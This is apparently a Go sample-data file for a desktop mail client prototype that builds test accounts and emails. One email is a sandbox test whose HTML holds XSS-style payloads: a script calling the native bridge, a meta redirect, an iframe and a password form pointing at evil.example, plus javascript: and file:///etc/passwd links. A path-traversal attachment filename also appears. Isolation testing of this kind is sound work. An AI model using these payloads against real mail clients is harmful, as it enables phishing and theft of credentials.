package sample

import (
	"bytes"
	"fmt"
	"image"
	"image/color"
	"image/draw"
	"image/png"
	"strings"
	"time"

	"mailo/internal/webview"
)

// MessageKey uniquely identifies an email across accounts, folders, and UIDVALIDITY.
type MessageKey struct {
	AccountID   string
	FolderName  string
	UIDValidity uint32
	UID         uint32
}

func (k MessageKey) String() string {
	return fmt.Sprintf("%s/%s/%d/%d", k.AccountID, k.FolderName, k.UIDValidity, k.UID)
}

// Attachment represents an email attachment (downloaded on demand).
type Attachment struct {
	ID          string
	Filename    string
	ContentType string
	Size        int64
	SampleData  []byte
}

// Email represents a single email entry in the prototype list & reader.
type Email struct {
	Key              MessageKey
	FromName         string
	FromAddr         string
	To               string
	Subject          string
	Snippet          string
	ReceivedAt       time.Time
	Unread           bool
	HasAttachments   bool
	Attachments      []Attachment
	PlainText        string
	HTML             string
	InlineResources  map[string]webview.Resource
	BodyCached       bool
	SimulatedDelayMs int // non-zero in prototype to test async out-of-order body return
	SubjCodeSource   string
	SubjCode         string
	SubjCodeParsed   bool
}

// Folder represents a mailbox folder under an account.
type Folder struct {
	Name                     string
	DisplayName              string
	SpecialUse               string
	UIDValidity              uint32
	NoSelect                 bool
	DisplayParent            string
	DisplayDepth             int
	FlattenedFromVirtualRoot bool
	DuplicateDisplayName     bool
	NeedsRecheck             bool
	UnreadCount              int
	UnreadKnown              bool
	HasMore                  bool
	Emails                   []*Email
}

// Account represents a mail account in the sidebar.
type Account struct {
	ID          string
	GroupID     string
	Provider    string // gmail | outlook | qq | 163
	UsesOAuth   bool
	Email       string
	DisplayName string
	NetworkMode string
	Enabled     bool // false = manually paused
	NotifyBadge bool // participate in menu bar unread count
	Expanded    bool
	ConnError   string
	Folders     []*Folder
}

func (a *Account) Label() string {
	if a.DisplayName != "" {
		return a.DisplayName
	}
	return a.Email
}

// Inbox locates the account's selectable INBOX by identity rather than assuming Folders[0].
func (a *Account) Inbox() *Folder {
	for _, f := range a.Folders {
		if f != nil && !f.NoSelect && strings.EqualFold(f.Name, "INBOX") {
			return f
		}
	}
	return nil
}

// FirstSelectableFolder returns the selectable INBOX if present, otherwise the first selectable folder.
func (a *Account) FirstSelectableFolder() *Folder {
	if inbox := a.Inbox(); inbox != nil {
		return inbox
	}
	for _, f := range a.Folders {
		if f != nil && !f.NoSelect {
			return f
		}
	}
	return nil
}

// BuildSampleAccounts creates two realistic sample accounts with 50+ emails
// covering every Milestone 1 prototype verification scenario.
func BuildSampleAccounts() []*Account {
	now := time.Now()
	bannerPNG := makeSampleBannerPNG()

	gmailInbox := []*Email{
		{
			Key:        MessageKey{AccountID: "sample-gmail", FolderName: "INBOX", UIDValidity: 1, UID: 1001},
			FromName:   "安全测试样例",
			FromAddr:   "security-test@example.com",
			To:         "a@gmail.com",
			Subject:    "【隔离验证】脚本、外链、内嵌图与危险链接测试",
			Snippet:    "此邮件包含脚本、外链样式、cid 内嵌图、危险链接与合法链接，用于验证网页隔离边界。",
			ReceivedAt: now.Add(-12 * time.Minute),
			Unread:     true,
			BodyCached: true,
			PlainText:  "此邮件包含脚本、外链样式、cid 内嵌图、危险链接与合法链接。",
			HTML: `<html><head>
				<meta http-equiv="refresh" content="0;url=https://evil.example/redirect">
				<link rel="stylesheet" href="https://evil.example/remote.css">
				<style>@import url("https://evil.example/font.css"); .card { border: 1px solid #d0d3da; border-radius: 8px; padding: 14px; margin: 12px 0; }</style>
			</head><body>
				<script>window.mygo && window.mygo.call("should-never-run"); document.body.innerHTML = "XSS FAILED";</script>
				<iframe src="https://evil.example/embed"></iframe>
				<form action="https://evil.example/steal"><input type="password" value="1234"></form>
				<h2 style="margin-top:0">HTML 网页隔离验证样例</h2>
				<p>如果看到本段文字且页面未自动跳转，说明 <code>&lt;script&gt;</code>、<code>&lt;meta refresh&gt;</code>、<code>&lt;iframe&gt;</code> 和 <code>&lt;form&gt;</code> 均已拦截。</p>
				<div class="card">
					<p><strong>1. 本封邮件内嵌图片（应可见）：</strong></p>
					<img src="cid:banner@mailo" alt="Mailo 内嵌测试图" width="320">
				</div>
				<div class="card">
					<p><strong>2. 远程图片（未授权前应阻止，无外部请求）：</strong></p>
					<img src="https://example.com/remote-tracker.png" alt="远程图片占位">
				</div>
				<div class="card">
					<p><strong>3. 链接边界测试：</strong></p>
					<ul>
						<li><a href="javascript:alert('xss')">危险链接：javascript:alert()（应被禁用）</a></li>
						<li><a href="file:///etc/passwd">危险链接：file:///etc/passwd（应被禁用）</a></li>
						<li><a href="https://example.com" target="_blank" download="payload.sh">允许的外链：https://example.com（点击仅在系统浏览器打开，不开新窗、不下载）</a></li>
					</ul>
				</div>
			</body></html>`,
			InlineResources: map[string]webview.Resource{
				"banner@mailo": {ContentType: "image/png", Data: bannerPNG},
			},
		},
		{
			Key:            MessageKey{AccountID: "sample-gmail", FolderName: "INBOX", UIDValidity: 1, UID: 1002},
			FromName:       "张三",
			FromAddr:       "zhangsan@company.com",
			To:             "a@gmail.com",
			Subject:        "关于新版本的发布计划与附件评审",
			Snippet:        "昨天讨论的几个问题已经整理成文档，包含长正文滚动测试与示例附件下载。",
			ReceivedAt:     now.Add(-45 * time.Minute),
			Unread:         true,
			HasAttachments: true,
			BodyCached:     true,
			Attachments: []Attachment{
				{
					ID:          "att-1",
					Filename:    "../release-plan/2026-发布计划.txt",
					ContentType: "text/plain; charset=utf-8",
					Size:        128,
					SampleData:  []byte("Mailo 2026 发布计划示例附件\n1. 完成桌面原型验证\n2. 接入四类邮箱\n"),
				},
			},
			PlainText: "你好，昨天讨论的几个问题已经整理完成。",
			HTML:      buildLongChineseHTML(),
		},
		{
			Key:        MessageKey{AccountID: "sample-gmail", FolderName: "INBOX", UIDValidity: 1, UID: 1003},
			FromName:   "李明",
			FromAddr:   "liming@team.org",
			To:         "a@gmail.com",
			Subject:    "【纯文本样例】周三会议纪要与键盘翻页测试",
			Snippet:    "这是一封纯文本邮件，交由原生可选择文本控件展示，支持复制与独立滚动。",
			ReceivedAt: now.Add(-2 * time.Hour),
			Unread:     true,
			BodyCached: true,
			PlainText: "各位同事：\n\n这是一封纯文本邮件，交由 MyGo 原生可选择文本控件直接渲染，不经过 WKWebView。\n\n" +
				"一、本周进展\n1. 完成单实例启动唤醒与异常退出恢复。\n2. 完成三栏可拖动布局与本地偏好持久化。\n3. 验证菜单栏驻留与程序坞图标动态隐藏/恢复。\n\n" +
				"二、验证说明\n- 可以直接选中并复制这里的中文文本。\n- 在列表聚焦时按 ↑ / ↓ 切换邮件，按空格向下翻页。\n- 按 ⌘F 聚焦搜索框，输入中文单字或双字测试输入法选词。\n\n" +
				"三、长文本翻页填充\n" + repeatParagraphs("本段落用于测试纯文本阅读区的独立滚动与空格翻页行为，确保头部固定且正文滚动顺滑。", 16),
		},
		{
			Key:              MessageKey{AccountID: "sample-gmail", FolderName: "INBOX", UIDValidity: 1, UID: 1004},
			FromName:         "慢速加载模拟",
			FromAddr:         "async-delay@example.com",
			To:               "a@gmail.com",
			Subject:          "【乱序测试】延迟 900ms 返回的正文（切换账户/邮件不应串信）",
			Snippet:          "点开此邮件后立即切换到另一账户或另一封信，迟到结果应被丢弃。",
			ReceivedAt:       now.Add(-3 * time.Hour),
			Unread:           true,
			BodyCached:       false,
			SimulatedDelayMs: 900,
			PlainText:        "如果你已经切到其他账户或邮件却看到了这段文字，说明异步乱序保护失效了！",
			HTML:             `<html><body><h3>延迟 900ms 返回的正文</h3><p>如果切换邮件后看到本页，说明防串信核对失败；停留在此邮件则正常显示。</p></body></html>`,
		},
	}

	// Add 50 historical emails to test virtual scrolling and pending-new-mail stability.
	for i := 0; i < 50; i++ {
		uid := uint32(990 - i)
		unread := i < 1
		gmailInbox = append(gmailInbox, &Email{
			Key:        MessageKey{AccountID: "sample-gmail", FolderName: "INBOX", UIDValidity: 1, UID: uid},
			FromName:   fmt.Sprintf("历史发件人 %02d", i+1),
			FromAddr:   fmt.Sprintf("sender%02d@example.com", i+1),
			To:         "a@gmail.com",
			Subject:    fmt.Sprintf("历史邮件 #%02d：季度同步与系统架构讨论", i+1),
			Snippet:    fmt.Sprintf("第 %02d 封历史样例邮件，用于验证虚拟列表滚动稳定性、本地搜索及历史浏览时新邮件到达防跳动。", i+1),
			ReceivedAt: now.Add(-time.Duration(4+i*3) * time.Hour),
			Unread:     unread,
			BodyCached: true,
			PlainText:  fmt.Sprintf("这是第 %02d 封历史样例邮件的正文内容。\n\n发送时间早于近期邮件，可用于滚动到列表中部后测试「模拟新增 5 封 / 移走 2 封」功能，确认可见行与正文位置保持稳定。", i+1),
		})
	}

	gmailSent := []*Email{
		{
			Key:        MessageKey{AccountID: "sample-gmail", FolderName: "Sent", UIDValidity: 2, UID: 2001},
			FromName:   "a@gmail.com",
			FromAddr:   "a@gmail.com",
			To:         "zhangsan@company.com",
			Subject:    "Re: 关于新版本的发布计划",
			Snippet:    "收到，今晚前给出评审意见。",
			ReceivedAt: now.Add(-5 * time.Hour),
			Unread:     false,
			BodyCached: true,
			PlainText:  "收到，今晚前给出评审意见。",
		},
	}

	qqInbox := []*Email{
		{
			Key:        MessageKey{AccountID: "sample-qq", FolderName: "INBOX", UIDValidity: 10, UID: 3001},
			FromName:   "王五",
			FromAddr:   "wangwu@qq.com",
			To:         "c@qq.com",
			Subject:    "QQ 邮箱直连样例：周末聚餐安排",
			Snippet:    "周六晚上七点老地方见，请查收地址信息。",
			ReceivedAt: now.Add(-20 * time.Minute),
			Unread:     true,
			BodyCached: true,
			PlainText:  "周六晚上七点老地方见，地址已发在群里。",
			HTML:       `<html><body><h3>周末聚餐安排</h3><p>周六晚上七点老地方见，测试多账户快速切换时正文与图片授权是否完全隔离。</p></body></html>`,
		},
		{
			Key:        MessageKey{AccountID: "sample-qq", FolderName: "INBOX", UIDValidity: 10, UID: 3002},
			FromName:   "云服务通知",
			FromAddr:   "notice@cloud.example.cn",
			To:         "c@qq.com",
			Subject:    "账单提醒（未缓存正文测试：暂停账户时点开应提示启用）",
			Snippet:    "",
			ReceivedAt: now.Add(-6 * time.Hour),
			Unread:     true,
			BodyCached: false,
			PlainText:  "您的本月账单已生成，总计 0.00 元。",
		},
	}

	for i := 0; i < 12; i++ {
		uid := uint32(2990 - i)
		qqInbox = append(qqInbox, &Email{
			Key:        MessageKey{AccountID: "sample-qq", FolderName: "INBOX", UIDValidity: 10, UID: uid},
			FromName:   fmt.Sprintf("QQ 联系人 %02d", i+1),
			FromAddr:   fmt.Sprintf("friend%02d@qq.com", i+1),
			To:         "c@qq.com",
			Subject:    fmt.Sprintf("QQ 历史邮件 #%02d", i+1),
			Snippet:    "这是第二账户的样例邮件，用于验证 ⌘1 / ⌘2 账户切换与独立未读计数。",
			ReceivedAt: now.Add(-time.Duration(8+i*5) * time.Hour),
			Unread:     false,
			BodyCached: true,
			PlainText:  fmt.Sprintf("第二账户 c@qq.com 的第 %02d 封历史样例邮件。", i+1),
		})
	}

	return []*Account{
		{
			ID:          "sample-gmail",
			Provider:    "gmail",
			Email:       "a@gmail.com",
			NetworkMode: "全局代理",
			Enabled:     true,
			NotifyBadge: true,
			Expanded:    true,
			Folders: []*Folder{
				{Name: "INBOX", DisplayName: "收件箱", UnreadCount: countUnread(gmailInbox), UnreadKnown: true, Emails: gmailInbox},
				{Name: "Sent", DisplayName: "已发送", SpecialUse: "sent", UnreadCount: 0, UnreadKnown: true, Emails: gmailSent},
				{Name: "Spam", DisplayName: "垃圾邮件", SpecialUse: "junk", UnreadCount: 0, UnreadKnown: true, Emails: nil},
			},
		},
		{
			ID:          "sample-qq",
			Provider:    "qq",
			Email:       "c@qq.com",
			NetworkMode: "直连",
			Enabled:     true,
			NotifyBadge: true,
			Expanded:    false,
			Folders: []*Folder{
				{Name: "INBOX", DisplayName: "收件箱", UnreadCount: countUnread(qqInbox), UnreadKnown: true, Emails: qqInbox},
				{Name: "Sent", DisplayName: "已发送", SpecialUse: "sent", UnreadCount: 0, UnreadKnown: true, Emails: nil},
			},
		},
	}
}

func countUnread(emails []*Email) int {
	n := 0
	for _, m := range emails {
		if m.Unread {
			n++
		}
	}
	return n
}

func repeatParagraphs(line string, n int) string {
	var b bytes.Buffer
	for i := 1; i <= n; i++ {
		fmt.Fprintf(&b, "%02d. %s\n\n", i, line)
	}
	return b.String()
}

func buildLongChineseHTML() string {
	var b bytes.Buffer
	b.WriteString(`<html><body><h2 style="margin-top:0">关于新版本的发布计划与附件评审</h2>`)
	b.WriteString(`<p>你好，昨天讨论的几个问题已经整理完成，请查收下方长文并点击上方附件栏测试系统保存对话框。</p>`)
	b.WriteString(`<table border="1" cellpadding="8" cellspacing="0" style="border-collapse:collapse;width:100%;margin:12px 0">`)
	b.WriteString(`<tr><th>阶段</th><th>目标</th><th>状态</th></tr>`)
	b.WriteString(`<tr><td>里程碑 1</td><td>原生窗口、单实例、菜单栏与隔离 WKWebView</td><td>验证中</td></tr>`)
	b.WriteString(`<tr><td>里程碑 2</td><td>QQ/163 首批账户与代理隔离</td><td>待开始</td></tr>`)
	b.WriteString(`</table>`)
	for i := 1; i <= 18; i++ {
		fmt.Fprintf(&b, `<p><strong>第 %02d 节：</strong>正文区域独立滚动测试段落。固定原生邮件头保持在上方不动，当焦点在列表或正文时按下空格键应平滑向下翻一页，支持选中和复制中文内容。</p>`, i)
	}
	b.WriteString(`</body></html>`)
	return b.String()
}

// makeSampleBannerPNG builds a crisp 320x72 PNG banner in memory for cid: testing.
func makeSampleBannerPNG() []byte {
	w, h := 320, 72
	img := image.NewNRGBA(image.Rect(0, 0, w, h))
	draw.Draw(img, img.Bounds(), image.NewUniform(color.NRGBA{R: 82, G: 109, B: 232, A: 255}), image.Point{}, draw.Src)
	// Draw a clean white envelope glyph in the center.
	white := image.NewUniform(color.NRGBA{R: 255, G: 255, B: 255, A: 255})
	draw.Draw(img, image.Rect(130, 18, 190, 22), white, image.Point{}, draw.Src)
	draw.Draw(img, image.Rect(130, 50, 190, 54), white, image.Point{}, draw.Src)
	draw.Draw(img, image.Rect(130, 18, 134, 54), white, image.Point{}, draw.Src)
	draw.Draw(img, image.Rect(186, 18, 190, 54), white, image.Point{}, draw.Src)
	for i := 0; i < 28; i++ {
		img.SetNRGBA(134+i, 22+i/2, color.NRGBA{R: 255, G: 255, B: 255, A: 255})
		img.SetNRGBA(134+i, 23+i/2, color.NRGBA{R: 255, G: 255, B: 255, A: 255})
		img.SetNRGBA(185-i, 22+i/2, color.NRGBA{R: 255, G: 255, B: 255, A: 255})
		img.SetNRGBA(185-i, 23+i/2, color.NRGBA{R: 255, G: 255, B: 255, A: 255})
	}
	var buf bytes.Buffer
	_ = png.Encode(&buf, img)
	return buf.Bytes()
}
